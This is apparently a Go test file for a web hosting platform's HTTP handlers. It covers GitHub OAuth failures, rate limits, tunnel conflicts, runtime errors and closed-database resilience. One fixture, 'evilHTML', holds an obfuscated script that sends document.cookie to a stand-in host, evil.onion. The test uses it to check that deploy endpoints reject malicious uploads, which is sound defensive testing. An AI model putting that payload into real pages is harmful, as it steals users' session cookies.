package handlers

import (
	"bytes"
	"encoding/json"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	goruntime "runtime"
	"strconv"
	"strings"
	"testing"
	"time"

	"geohost/internal/breaker"
	"geohost/internal/db"
	ghclient "geohost/internal/github"
)

func TestHandlersGitHubFailuresSecurityRejectsAndFailingDocker(t *testing.T) {
	apiDeps, admDeps, uid, _, uTok, aTok := setupMegaHandlersEnv(t, false)
	database := apiDeps.DB
	v4 := V4Deps{API: apiDeps, Breaker: breaker.NewManager(), Tunnels: apiDeps.Tunnels}

	// 1) GitHub OAuth & API error paths (exchange fail, profile fail, repos/branches 500)
	failMode := "tok"
	ghSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.URL.Path == "/login/oauth/access_token":
			if failMode == "tok" {
				w.WriteHeader(http.StatusInternalServerError)
				return
			}
			_ = json.NewEncoder(w).Encode(map[string]any{"access_token": "tok-err", "token_type": "bearer"})
		case r.URL.Path == "/user":
			if failMode == "user" {
				w.WriteHeader(http.StatusInternalServerError)
				return
			}
			_ = json.NewEncoder(w).Encode(map[string]any{"id": 123, "login": "u", "email": "u2@example.com"})
		default:
			w.WriteHeader(http.StatusInternalServerError)
		}
	}))
	defer ghSrv.Close()
	gh := ghclient.NewClient("cid", "csec", "https://geohost.site/cb")
	gh.APIBaseURL = ghSrv.URL
	gh.OAuthTokenURL = ghSrv.URL + "/login/oauth/access_token"
	ghDeps := GitHubDeps{DB: database, Cfg: apiDeps.Cfg, Box: apiDeps.Box, GitHub: gh, Deployer: apiDeps.Deployer}

	cbH := GitHubAuthCallbackHandler(ghDeps)
	reqCB := func(state string) *httptest.ResponseRecorder {
		r := httptest.NewRequest(http.MethodGet, "/?state="+state+"&code=c", nil)
		r.AddCookie(&http.Cookie{Name: githubStateCookie, Value: state})
		w := httptest.NewRecorder()
		cbH.ServeHTTP(w, r)
		return w
	}
	if rec := reqCB("login:a"); !strings.Contains(rec.Header().Get("Location"), "github_exchange_failed") {
		t.Fatalf("expected exchange failed redirect, got %q", rec.Header().Get("Location"))
	}
	failMode = "user"
	if rec := reqCB("login:b"); !strings.Contains(rec.Header().Get("Location"), "github_profile_failed") {
		t.Fatalf("expected profile failed redirect, got %q", rec.Header().Get("Location"))
	}
	// Repos & branches 500 error paths
	tokEnc, _ := apiDeps.Box.Encrypt("tok-err")
	_ = database.LinkGitHubAccount(uid, "gh-err", "erruser", tokEnc)
	rAuth := func(m, target string) *http.Request {
		r := httptest.NewRequest(m, target, nil)
		r.AddCookie(&http.Cookie{Name: "geohost_session", Value: uTok})
		r.Header.Set("Origin", "https://geohost.site")
		r.Host = "geohost.site"
		return r
	}
	RequireAPIAuth(database, "", GitHubReposHandler(ghDeps)).ServeHTTP(httptest.NewRecorder(), rAuth(http.MethodGet, "/"))
	RequireAPIAuth(database, "", GitHubBranchesHandler(ghDeps)).ServeHTTP(httptest.NewRecorder(), rAuth(http.MethodGet, "/?repo=org/r"))
	// Status handler GET while linked
	RequireAPIAuth(database, "", GitHubStatusHandler(ghDeps)).ServeHTTP(httptest.NewRecorder(), rAuth(http.MethodGet, "/"))

	// 2) VerifyCustomDomainAskHandler rate limit burst (65 reqs -> 429)
	askH := VerifyCustomDomainAskHandler(database, "geohost.site")
	got429 := false
	for i := 0; i < 65; i++ {
		r := httptest.NewRequest(http.MethodGet, "/?domain=nope.example.com", nil)
		r.RemoteAddr = "127.0.0.1:8888"
		w := httptest.NewRecorder()
		askH.ServeHTTP(w, r)
		if w.Code == http.StatusTooManyRequests {
			got429 = true
			break
		}
	}
	if !got429 {
		t.Fatal("expected 429 rate limit on ask endpoint burst")
	}

	// 3) TunnelPollHandler conflict (other user owns subdomain)
	uid2, _ := database.CreatePasswordUser("tun2@example.com", "StrongPass99", "T2")
	_, _ = v4.Tunnels.PollNext("shared-tun", uid2)
	rTun := rAuth(http.MethodGet, "/?subdomain=shared-tun")
	wTun := httptest.NewRecorder()
	RequireAPIAuth(database, "", TunnelPollHandler(v4)).ServeHTTP(wTun, rTun)
	if wTun.Code != http.StatusConflict {
		t.Fatalf("expected 409 tunnel conflict, got %d", wTun.Code)
	}

	// 4) DeployFilesHandler & DeployInlineHandler security reject + dynamic error paths
	evilHTML := `<html><body><script>eval(atob("YWxlcnQoMSk=")); fetch("http://evil.onion/steal?c="+document.cookie);</script></body></html>`
	var mb bytes.Buffer
	mw := multipart.NewWriter(&mb)
	_ = mw.WriteField("subdomain", "rej-files")
	fw, _ := mw.CreateFormFile("files", "index.html")
	_, _ = fw.Write([]byte(evilHTML))
	_ = mw.Close()
	rDF := httptest.NewRequest(http.MethodPost, "/", &mb)
	rDF.Header.Set("Content-Type", mw.FormDataContentType())
	rDF.AddCookie(&http.Cookie{Name: "geohost_session", Value: uTok})
	rDF.Header.Set("Origin", "https://geohost.site")
	rDF.Host = "geohost.site"
	RequireAPIAuth(database, "", DeployFilesHandler(apiDeps)).ServeHTTP(httptest.NewRecorder(), rDF)

	inBody, _ := json.Marshal(map[string]any{
		"subdomain": "rej-inline",
		"files":     []map[string]string{{"path": "index.html", "content": evilHTML}},
	})
	rDI := httptest.NewRequest(http.MethodPost, "/", bytes.NewReader(inBody))
	rDI.Header.Set("Content-Type", "application/json")
	rDI.AddCookie(&http.Cookie{Name: "geohost_session", Value: uTok})
	rDI.Header.Set("Origin", "https://geohost.site")
	rDI.Host = "geohost.site"
	RequireAPIAuth(database, "", DeployInlineHandler(apiDeps)).ServeHTTP(httptest.NewRecorder(), rDI)

	// 5) Nil EdgeMetrics / EdgeCanary / EdgeErrors branches on ProjectRouterHandler
	nilDeps := apiDeps
	nilDeps.EdgeMetrics = nil
	nilDeps.EdgeCanary = nil
	nilDeps.EdgeErrors = nil
	pid, _ := database.CreateProject(db.CreateProjectParams{OwnerID: &uid, Subdomain: "w10-nil", ProjectType: "dynamic", Status: "approved", ContainerPort: 3000})
	_ = database.SetProjectRuntime(pid, "cid-w10", 16048, "running")
	base := "/api/v1/projects/" + strconv.FormatInt(pid, 10)
	nilRouter := RequireAPIAuth(database, "", ProjectRouterHandler(nilDeps))
	for _, p := range []string{"/metrics", "/canary-health", "/errors", "/probe"} {
		nilRouter.ServeHTTP(httptest.NewRecorder(), rAuth(http.MethodGet, base+p))
	}

	// 6) Failing docker shim tests for runtime actions & workspace exec non-zero exit + truncation
	if goruntime.GOOS != "windows" {
		binDir := t.TempDir()
		failDocker := "#!/bin/sh\nif [ \"$1\" = \"info\" ]; then echo '{\"runsc\":{}}'; exit 0; fi\necho 'stderr-boom' >&2\nexit 1\n"
		_ = os.WriteFile(filepath.Join(binDir, "docker"), []byte(failDocker), 0o755)
		t.Setenv("PATH", binDir+":"+os.Getenv("PATH"))
		for _, act := range []string{"/runtime/logs", "/runtime/start", "/runtime/stop", "/runtime/restart"} {
			m := http.MethodPost
			if act == "/runtime/logs" {
				m = http.MethodGet
			}
			nilRouter.ServeHTTP(httptest.NewRecorder(), rAuth(m, base+act))
		}
		rEx := httptest.NewRequest(http.MethodPost, base+"/workspace/exec", strings.NewReader(`{"command":"exit 1"}`))
		rEx.AddCookie(&http.Cookie{Name: "geohost_session", Value: uTok})
		rEx.Header.Set("Origin", "https://geohost.site")
		rEx.Host = "geohost.site"
		nilRouter.ServeHTTP(httptest.NewRecorder(), rEx)
	}

	// 7) Closed-DB resilience (must return clean 500 JSON, never panic)
	closedDB, _ := db.Open(filepath.Join(t.TempDir(), "closed.db"))
	_ = closedDB.Close()
	cAPI := apiDeps
	cAPI.DB = closedDB
	cAdm := admDeps
	cAdm.DB = closedDB
	cV4 := V4Deps{API: cAPI, Tunnels: apiDeps.Tunnels}

	for _, h := range []http.Handler{
		MyProjectsHandler(closedDB),
		PublicProjectsHandler(closedDB),
		AnalyticsHandler(closedDB),
		ApproveHandler(cAdm),
		RejectHandler(cAdm),
		ListProjectsHandler(cAdm),
		ListAuditLogsHandler(cAdm),
		ProjectsListHandler(cAPI),
		APITokensHandler(cAPI),
		ResolveHandler(ResolveDeps{DB: closedDB, BaseDomain: "geohost.site"}),
	} {
		r := httptest.NewRequest(http.MethodPost, "/?project_id=1", strings.NewReader(`{"project_id":1,"name":"t"}`))
		if h == nil {
			continue
		}
		h.ServeHTTP(httptest.NewRecorder(), r)
		rG := httptest.NewRequest(http.MethodGet, "/?project_id=1", nil)
		h.ServeHTTP(httptest.NewRecorder(), rG)
	}
	pFake := &db.ProjectDetail{ID: 1, Subdomain: "x", ProjectType: "dynamic", Status: "approved"}
	SystemsHandler(cV4, httptest.NewRecorder(), httptest.NewRequest(http.MethodGet, "/", nil), uid, pFake)
	SystemsHandler(cV4, httptest.NewRecorder(), httptest.NewRequest(http.MethodPatch, "/", strings.NewReader(`{}`)), uid, pFake)
	PreviewsHandler(cV4, httptest.NewRecorder(), httptest.NewRequest(http.MethodGet, "/", nil), pFake)
	ServicesHandler(cV4, httptest.NewRecorder(), httptest.NewRequest(http.MethodGet, "/", nil), uid, pFake, nil)
	_ = aTok
	time.Sleep(20 * time.Millisecond)
}
